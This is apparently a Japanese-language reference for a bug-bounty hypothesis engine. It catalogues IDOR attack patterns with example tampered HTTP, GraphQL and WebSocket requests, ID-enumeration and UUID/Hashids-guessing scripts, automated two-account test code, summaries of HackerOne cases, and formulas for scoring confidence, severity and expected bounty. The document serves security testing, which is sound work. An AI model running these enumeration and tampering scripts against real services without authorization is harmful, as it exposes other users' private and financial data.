# IDOR (Insecure Direct Object Reference) 攻撃パターンリファレンス

仮説エンジン (pt-hypothesis) が IDOR 仮説を生成するための完全リファレンス。
IDOR はバグバウンティで最も報告件数が多く、報奨金額も高い脆弱性クラスの一つ。

---

## 1. パターン分類

### 1A. URL パス内 ID

最も基本的かつ頻出のパターン。RESTful API で広く使われる。

```
GET /api/users/{user_id}/profile
GET /api/orders/{order_id}/invoice
GET /api/organizations/{org_id}/settings
DELETE /api/comments/{comment_id}
PUT /api/documents/{doc_id}
GET /api/v2/accounts/{account_id}/transactions
GET /api/projects/{project_id}/members
```

**検出の HTTP リクエスト例:**

```http
# Account A のリクエスト (正規)
GET /api/users/1337/profile HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ0eXAi...accountA_token
Cookie: session=abc123

# 攻撃: Account B のトークンで Account A のリソースにアクセス
GET /api/users/1337/profile HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ0eXAi...accountB_token
Cookie: session=def456
```

**ネストされたリソースの IDOR:**

```
GET /api/organizations/{org_id}/users/{user_id}/settings
GET /api/projects/{project_id}/tasks/{task_id}/attachments/{attachment_id}
```

ネストの場合、外側のIDと内側のIDの両方を操作可能。外側IDのみ変更、内側IDのみ変更、両方変更の3パターンをテストする。

---

### 1B. クエリパラメータ ID

```
GET /api/profile?user_id=1337
GET /api/invoice?account_id=42&month=2026-01
GET /api/export?org_id=99
GET /api/search?owner_id=1337&query=test
GET /api/report?team_id=5&format=pdf
GET /api/settings?workspace_id=abc123
```

**検出の HTTP リクエスト例:**

```http
# 正規リクエスト
GET /api/invoice?account_id=42&month=2026-01 HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ...tokenA

# 攻撃: account_id を変更
GET /api/invoice?account_id=43&month=2026-01 HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ...tokenA
```

---

### 1C. リクエストボディ ID

POST/PUT/PATCH リクエストのボディに含まれる ID。見落とされやすい。

```http
# JSON ボディ
POST /api/tasks HTTP/1.1
Content-Type: application/json

{
  "title": "New Task",
  "owner_id": 1337,
  "assignee_id": 42,
  "project_id": 99
}
```

```http
# 攻撃: owner_id を別ユーザーに変更
PUT /api/tasks/555 HTTP/1.1
Content-Type: application/json

{
  "title": "Updated Task",
  "owner_id": 9999
}
```

```http
# フォームデータ
POST /api/transfer HTTP/1.1
Content-Type: application/x-www-form-urlencoded

from_account=12345&to_account=67890&amount=100
```

**Mass Assignment と組み合わせた IDOR:**

```http
# ロール変更 (意図されていないフィールドの操作)
PATCH /api/users/me HTTP/1.1
Content-Type: application/json

{
  "name": "Normal User",
  "role_id": 1,
  "organization_id": 999
}
```

---

### 1D. GraphQL Node ID

GraphQL の Global Object Identification (Relay spec) で使われる base64 エンコード ID。

```graphql
# 正規クエリ
query {
  node(id: "VXNlcjoxMzM3") {
    ... on User {
      email
      name
      phoneNumber
    }
  }
}

# Base64 デコード: "User:1337"
# 攻撃: "User:1338" → Base64 → "VXNlcjoxMzM4"
query {
  node(id: "VXNlcjoxMzM4") {
    ... on User {
      email
      name
      phoneNumber
    }
  }
}
```

```graphql
# nodes クエリ (複数ID一括取得)
query {
  nodes(ids: ["VXNlcjoxMzM3", "VXNlcjoxMzM4", "VXNlcjoxMzM5"]) {
    ... on User {
      email
      name
    }
  }
}
```

```graphql
# Mutation での IDOR
mutation {
  updateUser(input: {
    id: "VXNlcjoxMzM4"  # 他人のID
    name: "Hacked"
  }) {
    user {
      id
      name
    }
  }
}
```

**GraphQL ID のデコード方法:**

```python
import base64

# Relay Global ID
encoded = "VXNlcjoxMzM3"
decoded = base64.b64decode(encoded).decode()
# => "User:1337"

# 攻撃用IDの生成
target_id = base64.b64encode(b"User:1338").decode()
# => "VXNlcjoxMzM4"

# よくあるフォーマット
# "User:1337"
# "gid://app-name/User/1337"
# "01HQJX5P3G..." (ULID)
# "{"type":"User","id":1337}" (JSON)
```

---

### 1E. ファイル参照 ID

アップロードされたファイルや生成されたドキュメントへの直接参照。

```
GET /uploads/{uuid}.pdf
GET /api/documents/{doc_id}/download
GET /api/attachments/{attachment_hash}
GET /storage/{bucket}/{filename}
GET /api/exports/{export_id}.csv
GET /files/{user_id}/{filename}
```

**検出の HTTP リクエスト例:**

```http
# ファイルダウンロード
GET /api/documents/doc_a1b2c3d4/download HTTP/1.1
Authorization: Bearer eyJ...tokenA

# 攻撃: 別のドキュメントIDを指定
GET /api/documents/doc_e5f6g7h8/download HTTP/1.1
Authorization: Bearer eyJ...tokenA
```

**署名付きURL の IDOR:**

```http
# 署名なしで直接アクセス可能か
GET /storage/user-uploads/1337/invoice-2026.pdf HTTP/1.1
# (認証ヘッダーなし)

# S3 署名付きURLの場合
# 署名パラメータを削除してアクセス可能か
GET https://bucket.s3.amazonaws.com/private/1337/file.pdf HTTP/1.1
# (X-Amz-Signature パラメータなしで)
```

---

### 1F. HTTP ヘッダー ID

カスタムヘッダーでテナント/ユーザーを指定するアーキテクチャ。API ゲートウェイやマイクロサービスで頻出。

```http
# テナントID ヘッダー
GET /api/dashboard HTTP/1.1
X-Tenant-Id: tenant_001
X-User-Id: 1337
X-Account-Id: acc_42
X-Organization-Id: org_99
X-Workspace-Id: ws_abc

# 攻撃: ヘッダー値を変更
GET /api/dashboard HTTP/1.1
X-Tenant-Id: tenant_002
Authorization: Bearer eyJ...tokenA
```

**JWT クレーム内の ID 操作:**

```
# JWT ペイロード (デコード)
{
  "sub": "1337",
  "org_id": "org_001",
  "role": "user",
  "tenant": "tenant_001"
}

# JWTの署名検証が不十分な場合、クレームを書き換え可能
# alg: none 攻撃、弱い秘密鍵、RS256→HS256 切り替えなど
```

---

### 1G. WebSocket メッセージ内 ID

WebSocket 接続でのリアルタイム通信における IDOR。

```json
// サブスクリプション (他人のチャンネルを購読)
{"action": "subscribe", "channel_id": "channel_1338"}

// データ取得
{"action": "get_messages", "conversation_id": "conv_999"}

// データ更新
{"action": "update", "resource_id": "res_42", "data": {"status": "deleted"}}

// 他人の通知を購読
{"action": "subscribe", "user_id": "1338", "event": "notifications"}
```

**WebSocket IDOR テストの HTTP Upgrade リクエスト:**

```http
GET /ws/chat HTTP/1.1
Host: target.example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Cookie: session=abc123

# 接続後のメッセージ
> {"action":"join","room_id":"room_other_user"}
< {"status":"joined","room_id":"room_other_user","messages":[...]}
```

---

## 2. ID 形式別の攻撃可能性

### 2A. 数値 (Auto-increment)

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.85 |
| **推測容易性** | 非常に高い |
| **例** | 1, 2, 3, ..., 1337, 1338 |
| **攻撃手法** | インクリメント/デクリメントで網羅的に探索 |

```python
# 探索スクリプト
import requests

headers = {"Authorization": "Bearer attacker_token"}
for target_id in range(1, 10000):
    resp = requests.get(
        f"https://target.example.com/api/users/{target_id}/profile",
        headers=headers
    )
    if resp.status_code == 200:
        print(f"[+] IDOR found: user_id={target_id}")
        print(f"    Data: {resp.json()}")
```

### 2B. UUID v4

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.25 |
| **推測容易性** | 非常に低い (122ビットのランダム性) |
| **例** | `550e8400-e29b-41d4-a716-446655440000` |
| **攻撃手法** | 他のエンドポイントからの漏洩が必須 |

```
漏洩源の例:
- GET /api/users → レスポンスに他ユーザーのUUIDが含まれる
- GET /api/teams/my-team/members → メンバーのUUID一覧
- GET /api/activity-log → アクティビティログにUUIDが含まれる
- WebSocket メッセージに他ユーザーのUUIDが含まれる
- HTML ソースにUUIDが埋め込まれている (data-user-id="...")
- API レスポンスヘッダー (X-Request-User-Id)
- エラーメッセージに含まれるUUID
- 公開プロフィールのURL (/profile/550e8400-...)
```

### 2C. UUID v1

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.55 |
| **推測容易性** | 中程度 (タイムスタンプ + MACアドレスベース) |
| **例** | `1ee4a152-c5b0-11ee-b7f8-325096b39f47` |
| **攻撃手法** | タイムスタンプから生成時刻を推測し、前後のUUIDを生成 |

```python
import uuid
import datetime

# UUID v1 のタイムスタンプを抽出
known_uuid = uuid.UUID("1ee4a152-c5b0-11ee-b7f8-325096b39f47")
# time フィールド: 100ナノ秒単位 (1582-10-15 からのオフセット)
timestamp = (known_uuid.time - 0x01b21dd213814000) / 1e7
dt = datetime.datetime.fromtimestamp(timestamp)
print(f"生成日時: {dt}")
# MACアドレス: 32:50:96:b3:9f:47

# 前後のUUIDを推測 (同一ノードから生成された場合)
# clock_seq と node を固定し、time を前後にずらす
for offset in range(-100, 101):
    candidate_time = known_uuid.time + offset
    candidate = uuid.UUID(
        fields=(
            candidate_time & 0xFFFFFFFF,  # time_low
            (candidate_time >> 32) & 0xFFFF,  # time_mid
            (candidate_time >> 48) & 0x0FFF | 0x1000,  # time_hi_version
            known_uuid.clock_seq_hi_variant,
            known_uuid.clock_seq_low,
            known_uuid.node
        )
    )
    print(f"Candidate: {candidate}")
```

### 2D. Slug (ユーザー名ベース)

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.60 |
| **推測容易性** | 中〜高 (ユーザー列挙が可能な場合) |
| **例** | `john-doe`, `admin`, `company-name` |
| **攻撃手法** | ユーザー列挙 → slug推測 → IDORアクセス |

```
列挙方法:
- /api/users?search=a → ユーザー名一覧
- /api/members → メンバー名一覧
- 公開プロフィール /users/{slug}
- ログイン試行のエラーメッセージ差異 ("ユーザーが存在しません" vs "パスワードが違います")
- パスワードリセットのメッセージ差異

攻撃:
GET /api/users/john-doe/settings
GET /api/organizations/company-name/billing
```

### 2E. Base64 エンコード ID

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.70 |
| **推測容易性** | デコードすると数値やJSONが露出 → 高い |
| **例** | `eyJ1c2VyX2lkIjoxMzM3fQ==` → `{"user_id":1337}` |
| **攻撃手法** | デコード → ID変更 → 再エンコード |

```python
import base64
import json

# デコード
encoded = "eyJ1c2VyX2lkIjoxMzM3fQ=="
decoded = base64.b64decode(encoded).decode()
print(decoded)  # {"user_id":1337}

# 改ざん
payload = json.loads(decoded)
payload["user_id"] = 1338
attack = base64.b64encode(json.dumps(payload).encode()).decode()
print(attack)  # eyJ1c2VyX2lkIjoxMzM4fQ==

# よくあるBase64内容:
# "1337" (単純な数値)
# "User:1337" (型:ID)
# {"type":"User","id":1337} (JSON)
# "org_001|user_1337" (複合ID)
```

### 2F. HashID (短いハッシュ)

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.45 |
| **推測容易性** | ライブラリのデフォルトsaltなら逆算可能 |
| **例** | `jR`, `k5N`, `NV` (Hashids ライブラリ) |
| **攻撃手法** | デフォルトsalt/alphabet での逆算、他エンドポイントからの列挙 |

```python
from hashids import Hashids

# デフォルトsalt での逆算
hashids = Hashids()  # salt="" がデフォルト
decoded = hashids.decode("jR")
print(decoded)  # (1337,)

# よく使われるsalt
common_salts = [
    "", "salt", "secret", "hashids", "my-salt",
    "this is my salt", "app-name"
]
for salt in common_salts:
    h = Hashids(salt=salt)
    try:
        result = h.decode("jR")
        if result:
            print(f"salt='{salt}' => {result}")
    except:
        pass

# 他エンドポイントからの列挙
# GET /api/users → [{"id": "jR"}, {"id": "k5N"}, ...]
# これらのIDで他のエンドポイントにアクセス
```

### 2G. Composite ID (org_id + user_id)

| 項目 | 値 |
|------|-----|
| **Confidence** | 0.50 |
| **推測容易性** | 片方を固定して探索可能 |
| **例** | `org_001-user_1337`, `42:1337`, `org001/usr1337` |
| **攻撃手法** | 片方を固定して他方をブルートフォース |

```
# パターン1: org_id を自分のものに固定、user_id を変更
GET /api/org_001/users/user_1338/profile

# パターン2: org_id を変更、user_id を自分のものに固定
GET /api/org_002/users/user_1337/profile

# パターン3: 両方変更
GET /api/org_002/users/user_1338/profile

# Composite ID がデリミタで区切られている場合
GET /api/resources/42:1338
GET /api/resources/42-1338
GET /api/resources/42_1338
```

---

## 3. 検出ロジック (仮説エンジン用)

### 3A. URL パスの正規表現パターン

```python
import re

# IDOR候補のURLパスパターン
IDOR_PATH_PATTERNS = [
    # 数値ID
    r'/api/[^/]+/(\d+)',
    r'/api/[^/]+/(\d+)/[^/]+',
    r'/api/v\d+/[^/]+/(\d+)',

    # UUID
    r'/api/[^/]+/([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})',

    # Base64風
    r'/api/[^/]+/([A-Za-z0-9+/]{4,}={0,2})',

    # HashID風 (短い英数字)
    r'/api/[^/]+/([a-zA-Z0-9]{2,8})(?:/|$)',

    # slug
    r'/api/[^/]+/([a-z0-9]+(?:-[a-z0-9]+)+)',

    # ネストされたリソース
    r'/api/[^/]+/(\d+)/[^/]+/(\d+)',
]

def detect_idor_in_url(url: str) -> list:
    """URLからIDOR候補のIDを検出"""
    candidates = []
    for pattern in IDOR_PATH_PATTERNS:
        matches = re.findall(pattern, url)
        if matches:
            candidates.append({
                "url": url,
                "pattern": pattern,
                "ids": matches,
                "id_format": classify_id_format(matches[0])
            })
    return candidates

def classify_id_format(id_value: str) -> dict:
    """ID形式を分類し、confidence を算出"""
    if re.match(r'^\d+$', id_value):
        return {"format": "numeric_autoincrement", "confidence": 0.85}
    elif re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$', id_value):
        return {"format": "uuid_v4", "confidence": 0.25}
    elif re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-1[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$', id_value):
        return {"format": "uuid_v1", "confidence": 0.55}
    elif re.match(r'^[A-Za-z0-9+/]{4,}={0,2}$', id_value):
        return {"format": "base64_encoded", "confidence": 0.70}
    elif re.match(r'^[a-z0-9]+(-[a-z0-9]+)+$', id_value):
        return {"format": "slug", "confidence": 0.60}
    elif re.match(r'^[a-zA-Z0-9]{2,8}$', id_value):
        return {"format": "hashid_short", "confidence": 0.45}
    else:
        return {"format": "unknown", "confidence": 0.30}
```

### 3B. パラメータ名パターン

```python
# 所有権/参照を示すパラメータ名パターン
IDOR_PARAM_PATTERNS = [
    # *_id パターン
    r'.*_id$',         # user_id, order_id, account_id
    r'.*Id$',          # userId, orderId, accountId
    r'.*ID$',          # userID, orderID

    # *_uuid パターン
    r'.*_uuid$',       # user_uuid
    r'.*Uuid$',        # userUuid

    # 参照パターン
    r'.*_ref$',        # order_ref
    r'.*_key$',        # api_key, access_key
    r'.*_token$',      # reset_token, invite_token
    r'.*_hash$',       # file_hash
    r'.*_slug$',       # org_slug, project_slug
    r'.*_code$',       # invite_code, coupon_code
    r'.*_number$',     # account_number, order_number

    # 直接名称
    r'^id$',
    r'^uid$',
    r'^pid$',
    r'^oid$',
    r'^owner$',
    r'^author$',
    r'^creator$',
    r'^assignee$',
    r'^recipient$',
    r'^sender$',
]

# 高優先度パラメータ (データの機密性が高い)
HIGH_PRIORITY_PARAMS = [
    'user_id', 'userId', 'account_id', 'accountId',
    'org_id', 'orgId', 'organization_id', 'organizationId',
    'owner_id', 'ownerId', 'creator_id', 'creatorId',
    'admin_id', 'adminId', 'customer_id', 'customerId',
    'patient_id', 'patientId', 'employee_id', 'employeeId',
    'order_id', 'orderId', 'invoice_id', 'invoiceId',
    'payment_id', 'paymentId', 'subscription_id',
    'document_id', 'file_id', 'report_id',
]
```

### 3C. レスポンス内の ID 漏洩検出

```python
import json
import re

def extract_ids_from_response(response_body: str, known_patterns: list) -> list:
    """APIレスポンスからID値を抽出し、他のエンドポイントでのIDOR候補とする"""
    leaked_ids = []

    try:
        data = json.loads(response_body)
    except json.JSONDecodeError:
        return leaked_ids

    def traverse(obj, path=""):
        if isinstance(obj, dict):
            for key, value in obj.items():
                current_path = f"{path}.{key}" if path else key

                # IDっぽいキー名をチェック
                if any(re.match(p, key) for p in IDOR_PARAM_PATTERNS):
                    if isinstance(value, (str, int)):
                        leaked_ids.append({
                            "path": current_path,
                            "value": str(value),
                            "format": classify_id_format(str(value)),
                        })

                traverse(value, current_path)
        elif isinstance(obj, list):
            for i, item in enumerate(obj):
                traverse(item, f"{path}[{i}]")

    traverse(data)
    return leaked_ids

# 使用例:
# GET /api/teams/my-team のレスポンスから他ユーザーのIDを抽出
# → そのIDで GET /api/users/{id}/profile にアクセス
```

### 3D. GraphQL Introspection からの IDOR 検出

```graphql
# まず Introspection でスキーマを取得
query IntrospectionQuery {
  __schema {
    types {
      name
      fields {
        name
        args {
          name
          type { name kind }
        }
        type { name kind }
      }
    }
  }
}

# node/nodes クエリが存在するか確認
# ID引数を持つQueryフィールドを列挙
# Mutation の input に id フィールドがあるものを列挙
```

```python
def detect_graphql_idor(schema: dict) -> list:
    """GraphQLスキーマからIDOR候補を検出"""
    candidates = []

    for type_info in schema.get("types", []):
        for field in type_info.get("fields", []):
            # node(id: ID!) パターン
            if field["name"] in ("node", "nodes"):
                candidates.append({
                    "type": "graphql_node",
                    "confidence": 0.80,
                    "field": field["name"],
                })

            # ID引数を持つフィールド
            for arg in field.get("args", []):
                if arg["name"] == "id" or arg["name"].endswith("Id"):
                    candidates.append({
                        "type": "graphql_id_arg",
                        "confidence": 0.70,
                        "field": f"{type_info['name']}.{field['name']}",
                        "arg": arg["name"],
                    })

    return candidates
```

---

## 4. テスト手順テンプレート

### 4A. 基本テスト手順

```
Step 1: 正規リクエストの記録
├─ Account A でログイン
├─ 対象エンドポイントに正規リクエスト送信
├─ レスポンスのステータスコード、ボディ、ヘッダーを記録
├─ リクエストに含まれるID値を全て記録
└─ レスポンスに含まれる他のID値も記録 (漏洩IDの収集)

Step 2: 別アカウントでの水平テスト
├─ Account B でログイン (同権限レベル)
├─ Account A のID値を使って同じリクエストを送信
├─ レスポンスを比較
│   ├─ 200 + Account A のデータ → IDOR確定 (Critical/High)
│   ├─ 200 + Account B のデータ → IDOR なし (正常にフィルタ)
│   ├─ 403 → 認可チェック正常
│   └─ 404 → IDが存在しない扱い (良い実装)
└─ diff を取得して証拠を保存

Step 3: 未認証テスト
├─ 認証ヘッダー/Cookieなしでリクエスト送信
├─ Account A のID値を使用
├─ レスポンスを確認
│   ├─ 200 + データ → 認証バイパス + IDOR (Critical)
│   ├─ 401/403 → 認証チェック正常
│   └─ リダイレクト → ログインページへ (正常)
└─ 結果を記録

Step 4: 権限レベル差テスト (垂直IDOR)
├─ 低権限ユーザー (viewer) で管理者 (admin) のリソースにアクセス
├─ 一般ユーザーでオーナーのリソースにアクセス
└─ 別組織のユーザーでアクセス (テナント間IDOR)

Step 5: HTTPメソッド変更テスト
├─ GET で取得できない場合、PUT/PATCH/DELETE で操作可能か
├─ POST → PUT に変更して既存リソースを上書き可能か
├─ OPTIONS メソッドで許可メソッド一覧を確認
└─ HEAD メソッドでステータスコードのみ確認 (データ存在確認)
```

### 4B. 自動化テスト (pt-authtest 連携)

```python
import requests
import json
from dataclasses import dataclass
from typing import Optional

@dataclass
class IDORTestResult:
    endpoint: str
    method: str
    id_param: str
    id_value: str
    account_a_status: int
    account_b_status: int
    unauthenticated_status: int
    account_a_body_hash: str
    account_b_body_hash: str
    is_vulnerable: bool
    severity: str
    evidence: str

def test_idor(
    endpoint: str,
    method: str,
    id_param: str,
    original_id: str,
    target_id: str,
    token_a: str,
    token_b: str,
) -> IDORTestResult:
    """IDOR テストの実行"""

    headers_a = {"Authorization": f"Bearer {token_a}"}
    headers_b = {"Authorization": f"Bearer {token_b}"}

    # Step 1: Account A (正規リクエスト)
    url_a = endpoint.replace(f"{{{id_param}}}", original_id)
    resp_a = requests.request(method, url_a, headers=headers_a)

    # Step 2: Account B で Account A のリソースにアクセス
    resp_b = requests.request(method, url_a, headers=headers_b)

    # Step 3: 未認証
    resp_unauth = requests.request(method, url_a)

    # 判定
    is_vulnerable = False
    severity = "none"

    if resp_b.status_code == 200 and resp_b.text == resp_a.text:
        is_vulnerable = True
        severity = "high"

    if resp_unauth.status_code == 200 and resp_unauth.text == resp_a.text:
        is_vulnerable = True
        severity = "critical"

    return IDORTestResult(
        endpoint=endpoint,
        method=method,
        id_param=id_param,
        id_value=original_id,
        account_a_status=resp_a.status_code,
        account_b_status=resp_b.status_code,
        unauthenticated_status=resp_unauth.status_code,
        account_a_body_hash=hash(resp_a.text),
        account_b_body_hash=hash(resp_b.text),
        is_vulnerable=is_vulnerable,
        severity=severity,
        evidence=resp_b.text[:500] if is_vulnerable else "",
    )
```

### 4C. レスポンス比較の詳細ロジック

```python
import hashlib
import json
from deepdiff import DeepDiff

def compare_responses(resp_a, resp_b) -> dict:
    """2つのレスポンスを詳細比較し、IDORの証拠を分析"""

    result = {
        "status_code_match": resp_a.status_code == resp_b.status_code,
        "body_exact_match": resp_a.text == resp_b.text,
        "content_length_a": len(resp_a.text),
        "content_length_b": len(resp_b.text),
    }

    # JSON レスポンスの場合、構造比較
    try:
        json_a = resp_a.json()
        json_b = resp_b.json()
        diff = DeepDiff(json_a, json_b, ignore_order=True)
        result["json_diff"] = str(diff)
        result["json_diff_count"] = len(diff)

        # Account A のデータが Account B のレスポンスに含まれるか
        # (IDOR の証拠)
        if not diff:
            result["verdict"] = "IDOR_CONFIRMED"
        elif len(diff) < 3:
            result["verdict"] = "IDOR_LIKELY"  # 微小な差異のみ
        else:
            result["verdict"] = "DIFFERENT_DATA"
    except json.JSONDecodeError:
        # HTML/テキストレスポンスの場合
        hash_a = hashlib.sha256(resp_a.text.encode()).hexdigest()
        hash_b = hashlib.sha256(resp_b.text.encode()).hexdigest()
        result["hash_match"] = hash_a == hash_b
        result["verdict"] = "IDOR_CONFIRMED" if hash_a == hash_b else "DIFFERENT_DATA"

    return result
```

---

## 5. HackerOne 公開レポートからの実例パターン

### 5A. Shopify: 注文ID パラメータ経由のIDOR — $15,000

```
概要: 注文エクスポート機能で order_id を変更することで、
他店舗の注文情報 (顧客名、住所、購入品目、金額) を取得可能。

エンドポイント:
GET /admin/api/2024-01/orders/{order_id}.json

攻撃手順:
1. 自店舗の注文 order_id=1001 のレスポンスを確認
2. order_id=1002 (他店舗の注文) に変更してリクエスト
3. 他店舗の顧客PII (個人情報) が返却された

ID形式: 数値 (auto-increment)
根本原因: order_id に対するテナント (店舗) レベルの所有権チェック漏れ
影響: 全店舗の注文データ漏洩
修正: テナント分離の WHERE 句追加
```

### 5B. GitLab: プロジェクトエクスポート経由のIDOR — $12,000

```
概要: プロジェクトのエクスポート機能で project_id を操作し、
プライベートリポジトリの全ソースコード + イシュー + CI設定を取得。

エンドポイント:
POST /api/v4/projects/{project_id}/export
GET /api/v4/projects/{project_id}/export/download

攻撃手順:
1. 自分のプロジェクト (project_id=100) でエクスポートを実行
2. project_id=200 (他ユーザーのプライベートプロジェクト) でエクスポートをトリガー
3. エクスポート完了後、downloadエンドポイントで .tar.gz 取得
4. プライベートリポジトリのソースコード + シークレットが含まれていた

ID形式: 数値 (auto-increment)
根本原因: エクスポートトリガーAPIでのプロジェクト所有権チェック漏れ
影響: 任意のプライベートリポジトリの完全ダウンロード
修正: project_membership の検証追加
```

### 5C. Uber: ドライバー収益情報のIDOR — $6,500

```
概要: ドライバー向けダッシュボードAPIで driver_uuid を変更し、
他のドライバーの収益情報 (旅行ごとの収入、チップ、評価) を閲覧。

エンドポイント:
GET /api/drivers/{driver_uuid}/earnings?week=2024-W15

攻撃手順:
1. 自分のドライバーアカウントで earnings API をコール
2. レスポンスに他のドライバーの UUID が含まれる場面を発見
   (チーム/フリート管理画面のメンバー一覧)
3. その UUID で earnings API をコール
4. 他ドライバーの週次収益明細が返却された

ID形式: UUID v4 (本来は推測困難だが、別APIで漏洩)
根本原因: /earnings エンドポイントが UUID の所有権を検証していなかった
影響: 全ドライバーの財務情報漏洩
修正: requesting_user と driver_uuid の一致検証
```

### 5D. HackerOne: レポートID経由の非公開レポート閲覧 — $10,000

```
概要: バグレポートの添付ファイルダウンロード機能で report_id を
変更し、他のハッカーが提出した非公開レポートの添付ファイルを取得。

エンドポイント:
GET /reports/{report_id}/attachments/{attachment_id}

攻撃手順:
1. 自分のレポート (report_id=100001) の添付ファイルURLを確認
2. report_id=100002 (他人の非公開レポート) に変更
3. attachment_id をインクリメント
4. 非公開レポートのスクリーンショット + PoC が取得できた

ID形式: 数値 (auto-increment) - report_id と attachment_id の両方
根本原因: 添付ファイルのアクセス制御がレポートレベルで適用されていなかった
影響: 全レポートの添付ファイル漏洩 (脆弱性情報の二次漏洩)
修正: レポートのアクセス権チェックを添付ファイルにも適用
```

### 5E. Slack: DM チャンネルID経由のメッセージ閲覧 — $3,000

```
概要: WebSocket経由でDMチャンネルを購読する際、channel_id の
所有権チェックが不十分で、他ユーザー間のDMを読み取り可能。

WebSocket メッセージ:
{"type": "subscribe", "channel_id": "D0123456789"}

攻撃手順:
1. 自分のDMチャンネル (D0123456780) を購読
2. channel_id をインクリメント (D0123456781, D0123456782, ...)
3. 他ユーザー間のDMメッセージがリアルタイムで受信された

ID形式: プレフィックス付き英数字 (D + 10桁数字)
根本原因: WebSocket のチャンネル購読でメンバーシップチェックが欠落
影響: 任意のDMチャンネルのリアルタイム盗聴
修正: subscribe 時のチャンネルメンバーシップ検証
```

---

## 6. 確信度・重大度・報奨金見込の算出基準

### 6A. 確信度 (Confidence) の算出

```python
def calculate_confidence(
    id_format: str,
    endpoint_criticality: str,
    auth_level: str,
    http_method: str,
) -> float:
    """IDOR 仮説の確信度を算出"""

    # ID形式のベーススコア
    id_format_scores = {
        "numeric_autoincrement": 0.85,
        "base64_encoded": 0.70,
        "slug": 0.60,
        "uuid_v1": 0.55,
        "composite": 0.50,
        "hashid_short": 0.45,
        "unknown": 0.30,
        "uuid_v4": 0.25,
    }
    base = id_format_scores.get(id_format, 0.30)

    # エンドポイントの重要度による補正
    criticality_multipliers = {
        "financial": 1.20,    # 金銭、請求、決済
        "pii": 1.15,          # 個人情報 (PII)
        "admin": 1.10,        # 管理機能
        "content": 1.00,      # 一般コンテンツ
        "public": 0.70,       # 公開データ
    }
    multiplier = criticality_multipliers.get(endpoint_criticality, 1.00)

    # 認証レベルによる補正
    auth_adjustments = {
        "none": 0.05,         # 認証なし → IDOR以前の問題
        "cookie_only": 0.10,  # CSRF併用の可能性
        "bearer_token": 0.00, # 標準的
        "api_key": -0.05,     # APIキーは管理が厳密な傾向
        "mutual_tls": -0.15,  # 厳密な認証
    }
    auth_adj = auth_adjustments.get(auth_level, 0.00)

    # HTTP メソッドによる補正
    method_adjustments = {
        "GET": 0.00,          # 読み取り (基本)
        "POST": 0.05,         # 作成 (やや見落とされやすい)
        "PUT": 0.05,          # 更新
        "PATCH": 0.05,        # 部分更新
        "DELETE": 0.10,       # 削除 (チェック漏れが多い)
    }
    method_adj = method_adjustments.get(http_method, 0.00)

    confidence = min(0.99, base * multiplier + auth_adj + method_adj)
    return round(confidence, 2)
```

### 6B. 重大度 (Severity) の算出

```python
def calculate_severity(
    data_sensitivity: str,
    user_impact: str,
    blast_radius: str,
    write_access: bool,
) -> str:
    """IDOR の重大度を算出 (CVSS 3.1 ベース)"""

    # データ機密性スコア
    sensitivity_scores = {
        "public": 1,
        "internal": 3,
        "confidential": 5,      # メール、プロフィール
        "restricted": 7,        # 財務情報、健康情報
        "critical": 9,          # 認証情報、決済情報、SSN
    }

    # ユーザー影響スコア
    impact_scores = {
        "negligible": 1,
        "low": 3,               # 情報閲覧のみ
        "medium": 5,            # 情報閲覧 + 一部操作
        "high": 7,              # データ改ざん可能
        "critical": 9,          # アカウント乗っ取り可能
    }

    # 影響範囲スコア
    radius_scores = {
        "single_user": 2,
        "team": 4,
        "organization": 6,
        "all_users": 8,
        "all_tenants": 10,
    }

    total = (
        sensitivity_scores.get(data_sensitivity, 5) * 0.35
        + impact_scores.get(user_impact, 5) * 0.30
        + radius_scores.get(blast_radius, 5) * 0.25
        + (3 if write_access else 0) * 0.10
    )

    if total >= 8.0:
        return "critical"
    elif total >= 6.0:
        return "high"
    elif total >= 4.0:
        return "medium"
    elif total >= 2.0:
        return "low"
    else:
        return "informational"
```

### 6C. 報奨金見込 (Bounty Estimate) の算出

```python
def estimate_bounty(severity: str, program_tier: str) -> dict:
    """報奨金の見込み額を算出"""

    # プログラムティア別の基準額 (USD)
    bounty_ranges = {
        "tier1": {  # Google, Apple, Microsoft, Meta
            "critical": (10000, 50000),
            "high":     (5000, 20000),
            "medium":   (1000, 5000),
            "low":      (500, 2000),
        },
        "tier2": {  # Shopify, GitLab, Uber, Slack
            "critical": (5000, 25000),
            "high":     (2500, 10000),
            "medium":   (500, 2500),
            "low":      (100, 500),
        },
        "tier3": {  # 中規模 SaaS
            "critical": (2000, 10000),
            "high":     (1000, 5000),
            "medium":   (200, 1000),
            "low":      (50, 200),
        },
        "tier4": {  # 小規模 / VDP
            "critical": (500, 2000),
            "high":     (200, 1000),
            "medium":   (50, 500),
            "low":      (0, 100),
        },
    }

    ranges = bounty_ranges.get(program_tier, bounty_ranges["tier3"])
    min_bounty, max_bounty = ranges.get(severity, (0, 0))

    return {
        "min": min_bounty,
        "max": max_bounty,
        "expected": (min_bounty + max_bounty) // 2,
        "currency": "USD",
        "notes": f"IDOR {severity} on {program_tier} program",
    }
```

### 6D. 総合スコアリングの例

```
例1: Shopify の注文API で数値IDのIDOR
├─ ID形式: numeric_autoincrement → confidence_base = 0.85
├─ エンドポイント: financial (注文/請求) → multiplier = 1.20
├─ 認証: bearer_token → adjustment = 0.00
├─ メソッド: GET → adjustment = 0.00
├─ 最終 confidence = min(0.99, 0.85 * 1.20) = 0.99
├─ データ機密性: restricted (顧客PII + 金額)
├─ 影響範囲: all_tenants (全店舗)
├─ severity = critical
├─ bounty_estimate (tier2) = $5,000 - $25,000
